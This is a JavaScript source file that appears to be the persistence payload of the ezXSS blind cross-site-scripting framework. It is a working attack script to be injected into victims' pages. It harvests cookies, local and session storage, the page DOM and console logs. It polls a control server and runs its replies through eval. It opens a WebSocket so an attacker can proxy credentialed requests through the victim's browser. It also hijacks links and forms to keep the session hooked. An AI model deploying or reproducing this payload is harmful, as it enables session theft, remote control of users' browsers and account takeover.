"undefined" == typeof window.console && (window.console = {
    log: function () { }, error: function () { }, warn: function () { },
    info: function () { }, debug: function () { }, trace: function () { }
});

var ez_we, ez_las, ez_ind, ez_exi, ez_q_pr, ez_q_rq, ez_q_p, ez_rec, ez_cid_fb;
if (void 0 === ez_ind) {
    ez_las = ""; ez_ind = null; ez_exi = !1; ez_q_pr = {}; ez_q_rq = []; ez_q_p = !1; ez_rec = null; ez_cid_fb = "";
}

function ez_hb() {
    try {
        if (ez_exi) return;
        var d = { method: "persist", type: "heartbeat", payload: ez_rD.payload, origin: ez_rD.origin, console: "" };
        try { d.clientid = ra_client(); } catch (e) { d.clientid = ""; }
        ez_cb(d, function(r) {
            if (r === "1") ez_pin();
        });
    } catch (e) {}
}

function ez_pin() {
    try {
        if (ez_exi) return;
        var c = console.ez || "";
        if (c.length > 65536) c = c.substring(0, 65536);
        var d = { method: "persist", type: "ping", payload: ez_rD.payload, origin: ez_rD.origin, console: c };
        try { d.clientid = ra_client(); } catch (e) { d.clientid = ""; }
        ez_cb(d, ez_eva);
    } catch (e) { }
}

function ez_stp() {
    null === ez_ind && (ez_ind = 1, window.setInterval(ez_hb, 5e3), window.setInterval(ez_pin, 3e4));
}

function ez_eva(input) {
    try { return eval(input); } catch (e) { }
}

function eze_ini() {
    ra_hL();
    ez_s();
    var sent = ez_rD.type;
    ez_cb(ez_rD, function (r) {
        if ("init" === sent) try { ra_adopt(r); } catch (e) { }
        var cid = "";
        try { cid = ra_client(); } catch (e) { cid = ""; }
        if (!/^[A-Za-z0-9]{8,64}$/.test(cid)) return;
        ez_stp();
        try {
            var p = localStorage.getItem("ezProxy");
            p && ez_soc(p, "1");
        } catch (t) { }
    });
}

function ez_persist() {
    eze_ini();
}

function ez_stop() {
    ez_exi = !0;
}

function ez_queue() {
    if (!ez_q_p && 0 !== ez_q_rq.length) {
        ez_q_p = !0;
        var e = ez_q_rq.shift();
        if (window.Promise) ez_fet(e.uri, e.method, e.postData).then((function (t) {
            var n = {
                clientid: ra_client(), statusCode: t.statusCode, body: t.body,
                request_uri: e.uri, content_type: t.contentType, headers: t.headers,
                pass: e.pass, origin: location.host, compressed: t.compressed || !1
            };
            e.requestId && (n.request_id = e.requestId);
            ez_we && ez_we.readyState === WebSocket.OPEN && ez_we.send(JSON.stringify(n));
            ez_q_p = !1;
            setTimeout(ez_queue, 25);
        }))["catch"]((function (t) {
            var n = {
                clientid: ra_client(), statusCode: 500,
                body: window.btoa ? btoa("Error: " + t.message) : "Error: " + t.message,
                request_uri: e.uri, content_type: "text/plain", headers: {},
                pass: e.pass, origin: location.host, compressed: !1
            };
            e.requestId && (n.request_id = e.requestId);
            ez_we && ez_we.readyState === WebSocket.OPEN && ez_we.send(JSON.stringify(n));
            ez_q_p = !1;
            setTimeout(ez_queue, 25);
        }));
        else {
            try {
                var t = ez_fet(e.uri, e.method, e.postData);
                if (t) {
                    var n = {
                        clientid: ra_client(), statusCode: t.statusCode, body: t.body,
                        request_uri: e.uri, content_type: t.contentType, headers: t.headers,
                        pass: e.pass, origin: location.host, compressed: t.compressed || !1
                    };
                    e.requestId && (n.request_id = e.requestId);
                    ez_we && ez_we.readyState === WebSocket.OPEN && ez_we.send(JSON.stringify(n));
                }
            } catch (err) {
                try {
                    var en = {
                        clientid: ra_client(), statusCode: 500,
                        body: window.btoa ? btoa("Error: " + err.message) : "Error: " + err.message,
                        request_uri: e.uri, content_type: "text/plain", headers: {},
                        pass: e.pass, origin: location.host, compressed: !1
                    };
                    e.requestId && (en.request_id = e.requestId);
                    ez_we && ez_we.readyState === WebSocket.OPEN && ez_we.send(JSON.stringify(en));
                } catch (x) { }
            }
            ez_q_p = !1;
            setTimeout(ez_queue, 25);
        }
    }
}

if (!console.ez) {
    var logTypes = ["log", "error", "warn"];
    function ra_fl(e, t) {
        for (var n = [], o = 0; o < t.length; o++) {
            var r = t[o];
            if ("object" == typeof r && null !== r) try {
                n.push(JSON.stringify(r));
            } catch (a) {
                n.push("[Object]");
            } else n.push(String(r));
        }
        return "[" + (new Date).toLocaleTimeString() + " " + e + "] " + n.join(" ") + "\n";
    }
    function ra_wc(e, t) {
        var n = console[e];
        console[e] = function () {
            try {
                console.ez = (ra_fl(t, arguments) + console.ez).substring(0, 65536);
                n.apply(console, arguments);
            } catch (e) { }
        };
    }
    console.ez = "";
    for (var i = 0; i < logTypes.length; i++) ra_wc(logTypes[i], logTypes[i].toUpperCase());
}

function ra_read(o) {
    var t = "", e;
    try {
        e = "localStorage" in window && null !== window.localStorage;
    } catch (p) {
        e = !1;
    }
    if (e) {
        try { t = localStorage.getItem(o) || ""; } catch (p) { t = ""; }
    } else {
        for (var a = document.cookie.split(";"), u = 0; u < a.length; u++) {
            for (var d = a[u]; " " == d.charAt(0);) d = d.substring(1);
            if (0 === d.indexOf(o + "=")) { t = d.substring(o.length + 1); break; }
        }
    }
    return t;
}

function ra_store(o, id) {
    var e;
    try {
        e = "localStorage" in window && null !== window.localStorage;
    } catch (p) {
        e = !1;
    }
    try {
        if (e) localStorage.setItem(o, id);
        else {
            var n = new Date;
            n.setFullYear(n.getFullYear() + 1);
            var l = n.toUTCString();
            l.indexOf("GMT") >= 0 && (l = l.replace("GMT", ""));
            document.cookie = o + "=" + id + ";expires=" + l + ";path=/";
        }
    } catch (t) { ez_cid_fb = id; }
    try { if (ra_read(o) !== id) { ez_cid_fb = id; } } catch (p) { ez_cid_fb = id; }
}

function ra_client() {
    if (ez_cid_fb) return ez_cid_fb;
    var o = "ezXSS_{{clientKey}}", t = ra_read(o);
    if (!t) {
        t = ra_read("ezXSS");
        if (t) ra_store(o, t);
    }
    return t;
}

function ra_adopt(id) {
    if ("string" != typeof id || !/^[A-Za-z0-9]{8,64}$/.test(id)) return;
    if (id === ra_client()) return;
    ra_store("ezXSS_{{clientKey}}", id);
}

function ra_hL() {
    if (!ez_exi) {
        ez_rD.type = "init";
        ez_rD.console = console.ez;
        try { ez_rD.screenshot = ""; } catch (e) { }
        try { ez_rD.clientid = ra_client(); } catch (e) { ez_rD.clientid = ""; }
        try { ez_rD.method = "persist"; } catch (e) { ez_rD.method = ""; }
        try { ez_rD.uri = ez_n(location.toString()); } catch (e) { ez_rD.uri = ""; }
        try { ez_rD.cookies = ez_n(document.cookie); } catch (e) { ez_rD.cookies = ""; }
        try { ez_rD.referer = "" != ez_las ? ez_n(ez_las) : ez_n(document.referrer); } catch (e) { ez_rD.referer = ""; }
        try { ez_rD["user-agent"] = ez_n(navigator.userAgent); } catch (e) { ez_rD["user-agent"] = ""; }
        try { ez_rD.origin = ez_n(location.origin); } catch (e) { ez_rD.origin = ""; }
        try { ez_rD.localstorage = ez_n(window.localStorage); } catch (e) { ez_rD.localstorage = ""; }
        try { ez_rD.sessionstorage = ez_n(window.sessionStorage); } catch (e) { ez_rD.sessionstorage = ""; }
        try { ez_rD.dom = ez_n(document.documentElement.outerHTML), ra_seh(); } catch (e) { ez_rD.dom = "", ra_seh(); }
    }
    function ra_seh() {
        ra_r();
    }
}

function ez_dol(e, t, n, p) {
    if (ez_las = ez_n(location.toString()), "" === n) {
        var o = e.match(/<title[^>]*>([^<]+)<\/title>/);
        n = o ? o[1] : "";
    }
    document.title = n;
    p || (window.history && window.history.pushState && window.history.pushState({ html: e, pageTitle: n, url: t }, "", t));
    document.getElementsByTagName("html")[0].innerHTML = e;
    window.scrollTo(0, 0);
    var r = document.createElement("div");
    r.innerHTML = e;
    for (var a = r.getElementsByTagName("script"), s = 0; s < a.length; s++) {
        for (var c = document.createElement("script"), u = a[s].attributes, d = 0; d < u.length; d++) {
            var l = u[d];
            c.setAttribute(l.name, l.value);
        }
        a[s].src ? c.src = a[s].src : c.textContent = a[s].textContent;
        document.body.appendChild(c);
        c.parentNode.removeChild(c);
    }
}

function ra_li(e) {
    var t = document.createElement("a");
    if (t.href = e, t.hostname === window.location.hostname) {
        if ("#" === e.slice(-1) && "" === t.hash) return;
        if ("" !== t.hash && t.href.replace(t.hash, "") === window.location.href.split("#")[0]) {
            var n = t.hash.replace("#", ""), o = document.getElementById(n);
            if (o) {
                var r = o.offsetTop;
                window.history && window.history.pushState && window.history.pushState("", document.title, t.href);
                window.scrollTo(0, r);
            }
            return;
        }
        var a = new XMLHttpRequest;
        a.onreadystatechange = function () {
            if (4 == a.readyState) {
                var ct = "";
                try { ct = a.getResponseHeader("Content-Type") || ""; } catch (x) { ct = ""; }
                if (a.status >= 200 && a.status < 300 && ct.toLowerCase().indexOf("text/html") !== -1) {
                    ez_dol(a.responseText, t.href, "");
                    eze_ini();
                } else location.href = t.href;
            }
        };
        a.onerror = function () {
            var w = window.open(t.href, "_blank");
            w && w.focus();
        };
        a.open("GET", t.href);
        a.send();
    } else {
        var w = window.open(t.href, "_blank");
        w && w.focus();
    }
}

function ez_hac(e) {
    for (var t = null, n = (e = e || window.event).target || e.srcElement; n;) {
        if (n.tagName && "a" === n.tagName.toLowerCase()) {
            t = n;
            break;
        }
        n = n.parentNode;
    }
    if (!t) return;
    var h = t.getAttribute("href");
    if (!h || "#" === h || 0 === h.indexOf("javascript:")) return;
    e.preventDefault ? e.preventDefault() : e.returnValue = !1;
    ra_li(h);
}

function ra_fo(e) {
    (e = e || window.event).preventDefault ? e.preventDefault() : e.returnValue = !1;
    if (this.method && "get" === ("" + this.method).toLowerCase()) {
        for (var ge = this.elements, gs = [], gi = 0; gi < ge.length; gi++) {
            var gu = ge[gi];
            if (gu.name && gu.value) gs.push(encodeURIComponent(gu.name) + "=" + encodeURIComponent(gu.value));
        }
        if (this.dataset && this.dataset.clickedButtonName && this.dataset.clickedButtonValue)
            gs.push(encodeURIComponent(this.dataset.clickedButtonName) + "=" + encodeURIComponent(this.dataset.clickedButtonValue));
        var gt = document.createElement("a");
        gt.href = this.action;
        var gbase = gt.href.split("#")[0].split("?")[0], gqs = gs.join("&");
        ra_li(gqs ? gbase + "?" + gqs : gbase);
        return;
    }
    var t = document.createElement("a");
    if (t.href = this.action, t.hostname === window.location.hostname) {
        var n, o = new XMLHttpRequest;
        if (o.open("POST", this.action, !0), o.onreadystatechange = function () {
            if (4 == o.readyState) {
                var ct = "";
                try { ct = o.getResponseHeader("Content-Type") || ""; } catch (x) { ct = ""; }
                if (o.status >= 200 && o.status < 300 && ct.toLowerCase().indexOf("text/html") !== -1) {
                    ez_dol(o.responseText, t.href, "");
                    eze_ini();
                } else location.href = t.href;
            }
        }, window.FormData)
            if (n = new FormData(this), this.dataset && this.dataset.clickedButtonName && this.dataset.clickedButtonValue)
                n.append(this.dataset.clickedButtonName, this.dataset.clickedButtonValue);
            else {
                var r = this.querySelector ? this.querySelector('button[type="submit"], input[type="submit"]') : null;
                r && n.append(r.name, r.value);
            }
        else {
            for (var a = this.elements, s = [], c = 0; c < a.length; c++) {
                var u = a[c];
                u.name && u.value && s.push(encodeURIComponent(u.name) + "=" + encodeURIComponent(u.value));
            }
            n = s.join("&");
            o.setRequestHeader("Content-Type", "application/x-www-form-urlencoded");
        }
        o.send(n);
    } else {
        var d = window.open(this.action, "_blank");
        d && d.focus && (this.target = "_blank", e.preventDefault && e.preventDefault(), this.submit());
    }
}

function ez_hab(e) {
    for (var t = e.target || e.srcElement; "button" !== t.tagName.toLowerCase() && "input" !== t.tagName.toLowerCase();) t = t.parentNode;
    var n = t.form;
    n.dataset && (n.dataset.clickedButtonName = t.name, n.dataset.clickedButtonValue = t.value);
}

function ez_hap(e) {
    if (e.state && void 0 !== e.state.html) {
        ez_dol(e.state.html, e.state.url, e.state.pageTitle, !0);
        eze_ini();
    } else if (null === e.state) location.reload();
}

function ez_fet(e, t, n) {
    if (window.Promise) return new Promise((function (o, r) {
        var a = new XMLHttpRequest;
        a.open(t, e, !0);
        a.withCredentials = !0;
        "POST" === t && n && a.setRequestHeader("Content-Type", "application/x-www-form-urlencoded");
        a.onreadystatechange = function () {
            if (4 === a.readyState) {
                var e = "";
                if (a.responseText) try {
                    e = window.btoa ? btoa(unescape(encodeURIComponent(a.responseText))) : a.responseText;
                } catch (u) {
                    e = a.responseText;
                }
                var t = {};
                try {
                    var n = a.getAllResponseHeaders();
                    if (n) for (var r = n.trim().split("\r\n"), s = 0; s < r.length; s++) {
                        var c = r[s].split(": ");
                        2 === c.length && (t[c[0].toLowerCase()] = c[1]);
                    }
                } catch (d) { }
                o({ statusCode: a.status, body: e, contentType: a.getResponseHeader("Content-Type"), headers: t, compressed: !1 });
            }
        };
        a.onerror = function () {
            r(new Error("Failed to load content"));
        };
        a.send(n);
    }));
    var o = new XMLHttpRequest;
    if (o.open(t, e, !1), "POST" === t && n && o.setRequestHeader("Content-Type", "application/x-www-form-urlencoded"), o.send(n), 4 === o.readyState) {
        var r = o.responseText;
        if (window.btoa && r) try {
            r = btoa(unescape(encodeURIComponent(r)));
        } catch (l) { }
        var a = {};
        try {
            var s = o.getAllResponseHeaders();
            if (s) for (var c = s.trim().split("\r\n"), u = 0; u < c.length; u++) {
                var d = c[u].split(": ");
                2 === d.length && (a[d[0].toLowerCase()] = d[1]);
            }
        } catch (l) { }
        return { statusCode: o.status, body: r, contentType: o.getResponseHeader("Content-Type"), headers: a, compressed: !1 };
    }
}

function ez_soc(e, t) {
    if (window.WebSocket) {
        if (ez_we && (ez_we.readyState === WebSocket.OPEN || ez_we.readyState === WebSocket.CONNECTING)) return;
        if (ez_we) {
            try { ez_we.onclose = null, ez_we.onerror = null, ez_we.onmessage = null, ez_we.onopen = null; } catch (c) { }
            try { ez_we.close(); } catch (c) { }
        }
        (ez_we = new WebSocket("wss://" + e)).onopen = function () {
            var h = { clientid: ra_client(), pass: t, origin: location.host };
            ez_we.send(JSON.stringify(h));
        };
        ez_we.onmessage = function (e) {
            try {
                var n = JSON.parse(e.data);
                if ("GET" == n.method || "POST" == n.method) {
                    var o = n.request_id;
                    ez_q_rq.push({ uri: n.request_uri, method: n.method, postData: n.postData, requestId: o, pass: t });
                    ez_q_p || setTimeout(ez_queue, 10);
                }
            } catch (r) { }
        };
        ez_we.onerror = function (e) { };
        ez_we.onclose = function () {
            null === ez_rec && (ez_rec = setTimeout((function () { ez_rec = null; ez_soc(e, t); }), 5e3));
        };
    }
}

function ra_r() {
    if (!ez_exi) {
        for (var e = document.getElementsByTagName("a"), t = 0; t < e.length; t++) {
            var n = e[t];
            n.addEventListener ? n.addEventListener("click", ez_hac, !1) : n.attachEvent && n.attachEvent("onclick", ez_hac);
        }
        var o = document.getElementsByTagName("form");
        for (t = 0; t < o.length; t++) {
            var r = o[t], a = r.querySelectorAll ? r.querySelectorAll('button[type="submit"], input[type="submit"]') : [];
            r.addEventListener ? r.addEventListener("submit", ra_fo, !1) : r.attachEvent && r.attachEvent("onsubmit", ra_fo);
            for (var s = 0; s < a.length; s++) {
                var c = a[s];
                c.addEventListener ? c.addEventListener("click", ez_hab, !1) : c.attachEvent && c.attachEvent("onclick", ez_hab);
            }
        }
        window.addEventListener ? window.addEventListener("popstate", ez_hap, !1) : window.attachEvent && window.attachEvent("onpopstate", ez_hap);
    }
}
